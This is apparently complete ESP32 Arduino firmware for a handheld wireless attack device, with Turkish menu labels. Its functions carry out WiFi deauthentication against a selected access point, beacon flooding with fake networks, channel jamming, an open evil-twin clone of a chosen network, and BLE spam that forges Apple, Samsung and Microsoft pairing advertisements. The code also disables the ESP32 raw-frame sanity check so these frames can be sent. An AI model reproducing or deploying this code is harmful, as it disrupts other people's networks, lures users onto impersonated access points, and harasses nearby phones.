#include <Wire.h>
#include <U8g2lib.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_gap_ble_api.h>
#include <BLEDevice.h>
#include <BLEScan.h>
#include <BLEAdvertising.h>
#include <BLEAdvertisedDevice.h>

extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
  return 0;
}
extern "C" int esp_wifi_internal_tx(wifi_interface_t ifx, void *buffer, uint16_t len);

#define OLED_SDA   21
#define OLED_SCL   22

#define BTN_UP    32
#define BTN_DOWN  33
#define BTN_OK    25
#define BTN_BACK  26
#define BTN_AUX   27

U8G2_SSD1306_128X64_NONAME_F_HW_I2C u8g2(U8G2_R0, U8X8_PIN_NONE);

const char* menuItems[] = {
  "WiFi Tara", "Deauth Saldir", "Beacon Flood", "Kanal Jam",
  "Klon AP", "BLE Tara", "BLE Spam", "BLE Advert Flood", "Hakkinda"
};
const int menuCount = 9;
const int MENU_VISIBLE = 6;
int cursor = 0;

const uint8_t btnPins[5] = {BTN_UP, BTN_DOWN, BTN_OK, BTN_BACK, BTN_AUX};
bool btnLast[5];
unsigned long btnTime[5];

bool pressed(int i) {
  bool now = (digitalRead(btnPins[i]) == LOW);   // pull-up: LOW = basili
  bool result = false;
  if (now && !btnLast[i] && (millis() - btnTime[i] > 50)) {
    result = true;
    btnTime[i] = millis();
  }
  btnLast[i] = now;
  return result;
}

void drawMenu() {
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_6x10_tr);
  int start = cursor >= MENU_VISIBLE ? cursor - MENU_VISIBLE + 1 : 0;
  for (int i = 0; i < MENU_VISIBLE && start + i < menuCount; i++) {
    int idx = start + i;
    u8g2.setCursor(0, 10 + i * 10);
    u8g2.print(idx == cursor ? ">" : " ");
    u8g2.print(" ");
    u8g2.print(menuItems[idx]);
  }
  u8g2.sendBuffer();
}

// ---------- WiFi tarama ----------
void scanWifi() {
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_6x10_tr);
  u8g2.drawStr(0, 12, "Taraniyor...");
  u8g2.sendBuffer();

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);
  int n = WiFi.scanNetworks();

  Serial.printf("\n=== %d ag bulundu ===\n", n);
  int shown = (n < 4) ? n : 4;
  u8g2.clearBuffer();
  u8g2.setCursor(0, 10);
  u8g2.printf("%d ag bulundu", n);
  for (int i = 0; i < n; i++) {
    Serial.printf("[%d] SSID:%s  RSSI:%d  CH:%d  BSSID:%s\n",
      i, WiFi.SSID(i).c_str(), WiFi.RSSI(i), WiFi.channel(i), WiFi.BSSIDstr(i).c_str());
    if (i < shown) {
      u8g2.setCursor(0, 22 + i * 10);
      u8g2.printf("%d %s %d", WiFi.channel(i),
        WiFi.SSID(i).substring(0, 16).c_str(), WiFi.RSSI(i));
    }
  }
  u8g2.drawStr(0, 62, "BACK: menu");
  u8g2.sendBuffer();
  while (!pressed(3)) delay(10);
  WiFi.scanDelete();
}

// ---------- Hedef AP secimi ----------
bool pickAP(String &ssid, uint8_t *bssid, uint8_t &channel) {
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_6x10_tr);
  u8g2.drawStr(0, 12, "Taraniyor...");
  u8g2.sendBuffer();

  WiFi.mode(WIFI_STA);
  WiFi.setSleep(false);
  WiFi.disconnect();
  delay(100);
  int n = WiFi.scanNetworks();
  if (n <= 0) return false;

  int sel = 0;
  bool chosen = false;
  while (!chosen) {
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x10_tr);
    u8g2.setCursor(0, 10);
    u8g2.printf("%d/%d OK:sec BACK:cik", sel + 1, n);
    for (int k = 0; k < 4; k++) {
      int idx = sel + k;
      if (idx >= n) break;
      u8g2.setCursor(0, 22 + k * 10);
      u8g2.printf("%c %s %d", idx == sel ? '>' : ' ',
        WiFi.SSID(idx).substring(0, 15).c_str(), WiFi.channel(idx));
    }
    u8g2.sendBuffer();
    if (pressed(0) && sel > 0) sel--;
    if (pressed(1) && sel < n - 1) sel++;
    if (pressed(3)) break;
    if (pressed(2)) chosen = true;
    delay(20);
  }
  if (!chosen) { WiFi.scanDelete(); return false; }

  ssid = WiFi.SSID(sel);
  channel = WiFi.channel(sel);
  memcpy(bssid, WiFi.BSSID(sel), 6);
  WiFi.scanDelete();
  return true;
}

// ---------- Deauth (sadece secilen AP) ----------
bool sendDeauthFrame(const uint8_t *bssid, const uint8_t *client) {
  uint8_t frame[26];
  frame[0] = 0xC0; frame[1] = 0x00; frame[2] = 0x00; frame[3] = 0x00;
  memcpy(&frame[4], client, 6);
  memcpy(&frame[10], bssid, 6);
  memcpy(&frame[16], bssid, 6);
  frame[22] = 0x00; frame[23] = 0x00;
  frame[24] = 0x07; frame[25] = 0x00;
  return esp_wifi_internal_tx(WIFI_IF_STA, frame, sizeof(frame)) == ESP_OK;
}

void attackDeauth() {
  String ssid;
  uint8_t bssid[6];
  uint8_t ch;
  if (!pickAP(ssid, bssid, ch)) return;

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  esp_wifi_set_promiscuous(true);

  uint8_t broadcast[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
  unsigned long sent = 0, fail = 0;

  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_6x10_tr);
  u8g2.setCursor(0, 10); u8g2.print("Hedef:"); u8g2.print(ssid.substring(0, 14));
  u8g2.setCursor(0, 24); u8g2.print("Kanal:"); u8g2.print(ch);
  u8g2.drawStr(0, 40, "BACK: durdur");
  u8g2.sendBuffer();
  Serial.printf("\nDeauth basladi: %s CH:%d\n", ssid.c_str(), ch);

  while (!pressed(3)) {
    if (sendDeauthFrame(bssid, broadcast)) sent++; else fail++;
    if (sent % 200 == 0) {
      u8g2.setCursor(0, 56);
      u8g2.printf("OK:%lu FAIL:%lu   ", sent, fail);
      u8g2.sendBuffer();
    }
    delay(4);
  }
  Serial.printf("Deauth bitti: OK:%lu FAIL:%lu\n", sent, fail);
  esp_wifi_set_promiscuous(false);
  WiFi.disconnect();
}

// ---------- Beacon Flood ----------
uint16_t buildBeacon(uint8_t *buf, const uint8_t *bssid, const char *ssid, uint8_t ch) {
  uint8_t len = strlen(ssid);
  if (len > 32) len = 32;
  uint16_t i = 0;
  memset(buf, 0, 128);
  buf[i++] = 0x80; buf[i++] = 0x00; buf[i++] = 0x00; buf[i++] = 0x00;
  for (int k = 0; k < 6; k++) buf[i++] = 0xFF;
  for (int k = 0; k < 6; k++) buf[i++] = bssid[k];
  for (int k = 0; k < 6; k++) buf[i++] = bssid[k];
  buf[i++] = 0x00; buf[i++] = 0x00;
  for (int k = 0; k < 8; k++) buf[i++] = 0x00;
  buf[i++] = 0x64; buf[i++] = 0x00;
  buf[i++] = 0x01; buf[i++] = 0x00;
  buf[i++] = 0x00; buf[i++] = len;
  memcpy(&buf[i], ssid, len); i += len;
  buf[i++] = 0x01; buf[i++] = 0x08;
  buf[i++] = 0x82; buf[i++] = 0x84; buf[i++] = 0x8B; buf[i++] = 0x96;
  buf[i++] = 0x0C; buf[i++] = 0x12; buf[i++] = 0x18; buf[i++] = 0x24;
  buf[i++] = 0x03; buf[i++] = 0x01; buf[i++] = ch;
  return i;
}

void attackBeacon() {
  const char* bases[] = {"FreeWiFi","KafeNet","Guest","Hotspot","Mobil","Kutuphane","Otogar"};
  const int baseCount = sizeof(bases) / sizeof(bases[0]);
  uint8_t frame[128];
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  esp_wifi_set_promiscuous(true);
  unsigned long sent = 0;
  uint8_t ch = 1;
  Serial.println("\nBeacon Flood basladi");
  while (!pressed(3)) {
    for (int k = 0; k < 60; k++) {
      char ssid[40];
      snprintf(ssid, sizeof(ssid), "%s-%04X",
        bases[random(baseCount)], (unsigned)random(0xFFFF));
      uint8_t mac[6];
      mac[0] = 0x02;
      for (int j = 1; j < 6; j++) mac[j] = random(256);
      esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
      uint16_t len = buildBeacon(frame, mac, ssid, ch);
      esp_wifi_internal_tx(WIFI_IF_STA, frame, len);
      sent++;
    }
    ch = (ch % 13) + 1;
    if (sent % 600 < 60) {
      u8g2.clearBuffer();
      u8g2.setFont(u8g2_font_6x10_tr);
      u8g2.drawStr(0, 16, "Beacon Flood");
      u8g2.setCursor(0, 32); u8g2.printf("paket:%lu", sent);
      u8g2.drawStr(0, 52, "BACK: durdur");
      u8g2.sendBuffer();
    }
    delay(2);
  }
  esp_wifi_set_promiscuous(false);
  WiFi.disconnect();
}

// ---------- Kanal Jam ----------
void attackJam() {
  uint8_t frame[64];
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  esp_wifi_set_promiscuous(true);
  unsigned long sent = 0;
  Serial.println("\nKanal Jam basladi");
  while (!pressed(3)) {
    uint8_t ch = random(1, 14);
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    memset(frame, 0, sizeof(frame));
    frame[0] = 0x08; frame[1] = 0x00; frame[2] = 0x00; frame[3] = 0x00;
    for (int k = 4; k < 10; k++) frame[k] = 0xFF;
    frame[10] = 0x02; for (int k = 11; k < 16; k++) frame[k] = random(256);
    frame[16] = 0x02; for (int k = 17; k < 22; k++) frame[k] = random(256);
    for (int k = 32; k < 64; k++) frame[k] = random(256);
    esp_wifi_internal_tx(WIFI_IF_STA, frame, sizeof(frame));
    sent++;
    if (sent % 500 == 0) {
      u8g2.clearBuffer();
      u8g2.setFont(u8g2_font_6x10_tr);
      u8g2.drawStr(0, 16, "Kanal Jam");
      u8g2.setCursor(0, 32); u8g2.printf("kanal:%d paket:%lu", ch, sent);
      u8g2.drawStr(0, 52, "BACK: durdur");
      u8g2.sendBuffer();
    }
    delay(1);
  }
  esp_wifi_set_promiscuous(false);
  WiFi.disconnect();
}

// ---------- Klon AP ----------
void attackCloneAP() {
  String ssid;
  uint8_t bssid[6];
  uint8_t ch;
  if (!pickAP(ssid, bssid, ch)) return;

  WiFi.persistent(false);
  WiFi.disconnect();
  WiFi.mode(WIFI_AP);
  esp_wifi_set_mac(WIFI_IF_AP, bssid);
  WiFi.softAPConfig(IPAddress(192,168,4,1), IPAddress(192,168,4,1), IPAddress(255,255,255,0));
  bool ok = WiFi.softAP(ssid.c_str(), nullptr, ch);

  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_6x10_tr);
  u8g2.drawStr(0, 12, ok ? "Klon AP acik" : "AP acilamadi");
  u8g2.setCursor(0, 26); u8g2.print("SSID:"); u8g2.print(ssid.substring(0, 12));
  u8g2.setCursor(0, 38); u8g2.print("Acik klon (sifresiz)");
  u8g2.drawStr(0, 56, "BACK: kapat");
  u8g2.sendBuffer();
  Serial.printf("\nKlon AP acildi: %s CH:%d\n", ssid.c_str(), ch);

  while (!pressed(3)) delay(20);
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_STA);
}

// ---------- BLE ----------
bool bleInitOk = false;
BLEAdvertising *pAdv = nullptr;

void bleEnsureInit() {
  if (bleInitOk) return;
  BLEDevice::init("ESP32-BLE");
  pAdv = BLEDevice::getAdvertising();
  bleInitOk = true;
}

#define BLE_MAX 24
String bleAddr[BLE_MAX];
String bleName[BLE_MAX];
int bleRssi[BLE_MAX];
int bleN = 0;

void bleScan() {
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_6x10_tr);
  u8g2.drawStr(0, 12, "BLE taraniyor...");
  u8g2.sendBuffer();

  bleEnsureInit();
  BLEScan *scan = BLEDevice::getScan();
  scan->setActiveScan(true);
  scan->setInterval(100);
  scan->setWindow(99);
  BLEScanResults res = scan->start(3, false);

  bleN = 0;
  int cnt = res.getCount();
  Serial.printf("\n=== %d BLE cihaz ===\n", cnt);
  for (int i = 0; i < cnt && bleN < BLE_MAX; i++) {
    BLEAdvertisedDevice d = res.getDevice(i);
    bleAddr[bleN] = String(d.getAddress().toString().c_str());
    bleName[bleN] = d.haveName() ? String(d.getName().c_str()) : String("");
    bleRssi[bleN] = d.getRSSI();
    Serial.printf("[%d] %s  %s  RSSI:%d\n", bleN, bleAddr[bleN].c_str(), bleName[bleN].c_str(), bleRssi[bleN]);
    bleN++;
  }
  scan->clearResults();

  int sel = 0;
  while (true) {
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x10_tr);
    u8g2.setCursor(0, 10);
    u8g2.printf("%d cihaz", bleN);
    for (int k = 0; k < 4; k++) {
      int idx = sel + k;
      if (idx >= bleN) break;
      u8g2.setCursor(0, 22 + k * 10);
      u8g2.printf("%c %s %d", idx == sel ? '>' : ' ',
        bleAddr[idx].substring(9, 17).c_str(), bleRssi[idx]);
    }
    u8g2.drawStr(0, 62, "UP/DOWN BACK");
    u8g2.sendBuffer();
    if (pressed(0) && sel > 0) sel--;
    if (pressed(1) && sel < bleN - 1) sel++;
    if (pressed(3)) break;
    delay(20);
  }
}

uint16_t buildAppleAudio(uint8_t *buf, uint8_t modelId) {
  static const uint8_t base[31] = {
    0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x02,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,
    0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00
  };
  memcpy(buf, base, 31);
  buf[7] = modelId;
  return 31;
}

uint16_t buildAppleSetup(uint8_t *buf, uint8_t action) {
  static const uint8_t base[23] = {
    0x16,0xff,0x4c,0x00,0x04,0x04,0x2a,0x00,0x00,0x00,0x0f,0x05,
    0xc1,0x01,0x60,0x4c,0x95,0x00,0x00,0x10,0x00,0x00,0x00
  };
  memcpy(buf, base, 23);
  buf[13] = action;
  return 23;
}

void attackBleSpam() {
  bleEnsureInit();
  esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);

  static const uint8_t modelIds[] = {
    0x02,0x03,0x05,0x06,0x09,0x0a,0x0b,0x0c,0x0e,0x0f,0x10,
    0x11,0x12,0x13,0x14,0x16,0x17,0x24,0x25,0x26,0x2e,0x2f
  };
  static const uint8_t actions[] = {
    0x00,0x06,0x20,0x2b,0xc0,0x0d,0x13,0x27,0x0b,0x09,0x02,0x1e,0x24
  };
  static const uint8_t samWatch[] = {
    0x75,0x00,0x00,0xC3,0xA3,0xD7,0xB1,0x17,0x40,0x52,0x64,0x64,0x00,0x01,0x04
  };
  static const uint8_t samBuds[] = {
    0x75,0x00,0x42,0x09,0x81,0x02,0x14,0x15,0x03,0x21,0x01,0x09,0xAB,
    0x0C,0x01,0x46,0x06,0x3C,0xDD,0x0A,0x00,0x00,0x00,0x00,0xA7,0x00
  };

  uint8_t buf[64];
  unsigned long sent = 0;

  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_6x10_tr);
  u8g2.drawStr(0, 16, "BLE Spam");
  u8g2.drawStr(0, 32, "Apple/Samsung/MS");
  u8g2.drawStr(0, 52, "BACK: durdur");
  u8g2.sendBuffer();
  Serial.println("\nBLE Spam basladi");

  while (!pressed(3)) {
    int kind = random(0, 6);
    BLEAdvertisementData data;

    if (kind == 0 || kind == 1) {
      uint16_t len = buildAppleAudio(buf, modelIds[random(sizeof(modelIds))]);
      data.addData(std::string((char*)buf, len));
      pAdv->setAdvertisementType(ADV_TYPE_SCAN_IND);
    } else if (kind == 2) {
      uint16_t len = buildAppleSetup(buf, actions[random(sizeof(actions))]);
      data.addData(std::string((char*)buf, len));
      pAdv->setAdvertisementType(ADV_TYPE_IND);
    } else if (kind == 3) {
      data.setManufacturerData(std::string((char*)samWatch, sizeof(samWatch)));
      pAdv->setAdvertisementType(ADV_TYPE_SCAN_IND);
    } else if (kind == 4) {
      data.setManufacturerData(std::string((char*)samBuds, sizeof(samBuds)));
      pAdv->setAdvertisementType(ADV_TYPE_SCAN_IND);
    } else {
      const char* names[] = {"BT-Headset","Speaker","Mouse","Keyboard"};
      char nm[20];
      snprintf(nm, sizeof(nm), "%s-%02X", names[random(4)], (unsigned)random(0xFF));
      uint16_t i = 0;
      buf[i++] = 0xFF;
      buf[i++] = 0x06; buf[i++] = 0x00;
      buf[i++] = 0x03; buf[i++] = 0x00; buf[i++] = 0x80;
      buf[i++] = 0x01;
      uint8_t nl = strlen(nm);
      buf[i++] = nl;
      memcpy(&buf[i], nm, nl); i += nl;
      buf[i++] = 0x00;
      data.addData(std::string((char*)buf, i));
      pAdv->setAdvertisementType(ADV_TYPE_IND);
    }

    esp_bd_addr_t addr;
    for (int k = 0; k < 6; k++) addr[k] = random(256);
    addr[0] |= 0xC0;

    pAdv->setDeviceAddress(addr, BLE_ADDR_TYPE_RANDOM);
    pAdv->setAdvertisementData(data);
    pAdv->start();
    delay(random(60, 120));
    pAdv->stop();

    sent++;
    if (sent % 20 == 0) {
      u8g2.setCursor(0, 44);
      u8g2.printf("paket:%lu     ", sent);
      u8g2.sendBuffer();
    }
  }
  pAdv->stop();
  Serial.printf("BLE Spam bitti: %lu paket\n", sent);
}

void attackBleFlood() {
  bleEnsureInit();
  esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);
  const char* bases[] = {"AirPods","Speaker","Watch","Band","TV","Car","Mouse"};
  unsigned long sent = 0;

  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_6x10_tr);
  u8g2.drawStr(0, 16, "BLE Advert Flood");
  u8g2.drawStr(0, 52, "BACK: durdur");
  u8g2.sendBuffer();

  while (!pressed(3)) {
    char nm[24];
    snprintf(nm, sizeof(nm), "%s-%04X",
      bases[random(sizeof(bases)/sizeof(bases[0]))], (unsigned)random(0xFFFF));

    esp_bd_addr_t addr;
    for (int k = 0; k < 6; k++) addr[k] = random(256);
    addr[0] |= 0xC0;

    BLEAdvertisementData data;
    data.setName(nm);
    pAdv->setAdvertisementType(ADV_TYPE_NONCONN_IND);
    pAdv->setDeviceAddress(addr, BLE_ADDR_TYPE_RANDOM);
    pAdv->setAdvertisementData(data);
    pAdv->start();
    delay(random(40, 90));
    pAdv->stop();

    sent++;
    if (sent % 20 == 0) {
      u8g2.setCursor(0, 32);
      u8g2.printf("%s        ", nm);
      u8g2.sendBuffer();
    }
  }
  pAdv->stop();
}

void aboutScreen() {
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_6x10_tr);
  u8g2.drawStr(0, 12, "HPZ. (Beta)");
  u8g2.drawStr(0, 26, "Attack");
  u8g2.drawStr(0, 38, "By Bloodfs22");
  u8g2.drawStr(0, 56, "BACK: menu");
  u8g2.sendBuffer();
  while (!pressed(3)) delay(10);
}

void setup() {
  Serial.begin(115200);
  for (int i = 0; i < 5; i++) {
    pinMode(btnPins[i], INPUT_PULLUP);   // dahili pull-up: buton -> GND
    btnLast[i] = true;                   // pull-up ile bosta HIGH
    btnTime[i] = millis();
  }
  randomSeed(micros());

  Wire.begin(OLED_SDA, OLED_SCL);
  u8g2.begin();
  u8g2.setFont(u8g2_font_6x10_tr);

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  drawMenu();
}

void loop() {
  if (pressed(0)) { cursor = (cursor + menuCount - 1) % menuCount; drawMenu(); }
  if (pressed(1)) { cursor = (cursor + 1) % menuCount; drawMenu(); }
  if (pressed(2)) {
    switch (cursor) {
      case 0: scanWifi();      break;
      case 1: attackDeauth();  break;
      case 2: attackBeacon();  break;
      case 3: attackJam();     break;
      case 4: attackCloneAP(); break;
      case 5: bleScan();       break;
      case 6: attackBleSpam(); break;
      case 7: attackBleFlood();break;
      case 8: aboutScreen();   break;
    }
    drawMenu();
  }
  delay(10);
}